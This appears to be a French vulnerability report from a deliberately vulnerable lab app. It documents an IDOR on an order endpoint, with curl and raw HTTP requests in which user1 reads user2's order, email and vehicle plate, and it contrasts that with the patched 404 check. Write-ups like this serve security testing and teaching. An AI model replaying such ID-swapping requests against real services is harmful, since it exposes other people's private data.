# VULN-01 — IDOR sur consultation d'ordre

**Endpoint :** `GET /api/orders/:id`
**Fichier vulnérable :** `backend/src/routes/orders.ts`

## Setup

- Connecté en tant que `user1@test.local` (`Password123!`).
- L'ordre `id=2` appartient à `user2` (cf. `backend/prisma/seed.ts`).

```bash
USER1_TOKEN=$(curl -s -X POST http://localhost:4000/api/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"user1@test.local","password":"Password123!"}' | jq -r .token)
```

## Requête HTTP brute (rejouable dans Burp)

```http
GET /api/orders/2 HTTP/1.1
Host: localhost:4000
Authorization: Bearer <USER1_TOKEN>
Accept: application/json
```

ou en curl :

```bash
curl -i http://localhost:4000/api/orders/2 \
  -H "Authorization: Bearer $USER1_TOKEN"
```

## Réponse vulnérable (branche `vulnerable`)

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
  "id": 2,
  "userId": 2,
  "vehicleId": 2,
  "title": "Révision 60 000 km",
  "description": "Vidange, filtres, plaquettes avant",
  "status": "in_progress",
  "totalPrice": 420.0,
  "createdAt": "2026-06-18T10:21:33.000Z",
  "updatedAt": "2026-06-18T10:21:33.000Z",
  "user": {
    "id": 2,
    "email": "user2@test.local",
    "displayName": "Lila Bernard"
  },
  "vehicle": { "id": 2, "plateNumber": "FX-902-RB" },
  "comments": []
}
```

→ `user1` lit l'ordre, l'email et les véhicules de `user2`.

## Réponse sécurisée (branche `secure`)

```http
HTTP/1.1 404 Not Found
Content-Type: application/json

{ "message": "Order not found" }
```

→ Le check `order.userId !== req.user.id && !isAdmin` rejette la requête (404 plutôt que 403 pour ne pas révéler l'existence de la ressource).

## Variante : admin

Avec `ADMIN_TOKEN` (admin légitime), la requête `GET /api/orders/2` renvoie l'ordre normalement sur les deux branches — l'admin a un accès légitime à tout.

## Capture (optionnel)

> Ajouter ici une capture Burp Suite / navigateur : `screenshots/vuln-01-idor.png`.
